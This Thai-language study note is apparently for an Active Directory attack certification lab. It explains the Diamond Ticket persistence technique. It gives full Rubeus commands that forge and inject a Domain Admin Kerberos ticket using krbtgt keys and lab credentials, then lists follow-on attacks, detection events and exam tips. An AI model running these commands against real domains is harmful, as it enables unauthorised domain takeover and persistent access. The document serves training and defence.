## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Domain Persistence** — หลังจากได้ krbtgt hash มาแล้ว ใช้สร้างตั๋วถาวรที่แอบตัวเองเป็น DA

---

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- สิทธิ์ที่ต้องมี: **Domain Admin** (เพื่อ DCSync เอา krbtgt AES key มา)
- เครื่องมือที่ต้องมี: **Rubeus.exe**
- ข้อมูลที่ต้องรู้ล่วงหน้า:
    - **krbtgt AES256 key** (ได้จาก DCSync)
    - FQDN ของ domain เช่น `dollarcorp.moneycorp.local`
    - FQDN ของ DC เช่น `dcorp-dc.dollarcorp.moneycorp.local`
    - User ID ที่จะแอบเป็น เช่น `500` = Administrator
    - Group ID ที่ต้องการ เช่น `512` = Domain Admins

---

## ⚔️ คำสั่งโจมตี (Attack Command)

วิธีที่ 1: **ใช้ credentials ของ user ปัจจุบัน** (ไม่ต้องรู้ password admin)



**AES 256**
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args diamond /krbkey:154cb6624b1d859f7080a6615adc488f09f92843879b3d914cbcb5a8c3cda848 /tgtdeleg /enctype:aes /ticketuser:administrator /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /ticketuserid:500 /groups:512 /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

**NTLM**
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args diamond /krbkey:4e9815869d2090ccfca61c1fe0d23986 /tgtdeleg /enctype:rc4 /ticketuser:administrator /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /ticketuserid:500 /groups:512 /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

**ไม่ใช้ rgrdeleg**
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args diamond /krbkey:154cb6624b1d859f7080a6615adc488f09f92843879b3d914cbcb5a8c3cda848 /user:student668 /rc4:657f2a7b75984bddca2beb88fc8f8bbe /enctype:aes /ticketuser:administrator /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /ticketuserid:500 /groups:512 /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

วิธีที่ 2: **ใช้ username + password ตรงๆ** (กรณีรู้ credential)

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args diamond /krbkey:154cb6624b1d859f7080a6615adc488f09f92843879b3d914cbcb5a8c3cda848 /user:john /password:Password123! /enctype:aes /ticketuser:administrator /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /ticketuserid:500 /groups:512 /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

---

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- ได้ Kerberos ticket ของ Administrator inject เข้า memory (`/ptt`)
- เปิด cmd.exe ขึ้นมาใหม่พร้อม DA privileges
- สามารถเข้าถึง DC และ resource ทุกอย่างในโดเมนได้

---

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- รัน **DCSync** เพื่อดึง hash ของ user อื่นๆ เพิ่มเติม
- เดินต่อไป **Cross Domain / Forest Trust attacks** ถ้ามี child domain

---

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- MDI ตรวจจับได้ยากกว่า Golden Ticket เพราะ TGT มีอยู่จริงในระบบ
- ถ้าใช้ `/tgtdeleg` จะมี TGS request ปกติออกไปก่อน ดูเป็น traffic ธรรมดา
- Event ที่ควรจับตา: **4768** (TGT requested) + **4672** (Special privileges assigned) ที่ดูผิดปกติ เช่น user ธรรมดาได้สิทธิ์ DA กะทันหัน

---

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- **Diamond ≠ Golden** — Diamond _แก้_ TGT จริง, Golden _ปลอม_ TGT ขึ้นมาใหม่
- `/tgtdeleg` ใช้แทน `/user` + `/password` ได้ เหมาะตอนที่เป็นแค่ domain user ธรรมดา
- ต้องมี **krbtgt AES key** ถึงจะทำได้ — ถ้ามีแค่ NTLM hash ก็ทำได้แต่ noisy กว่า
- Ticket ที่ได้มี **lifetime จริงจาก DC** ทำให้ดูน่าเชื่อถือกว่า Golden Ticket มาก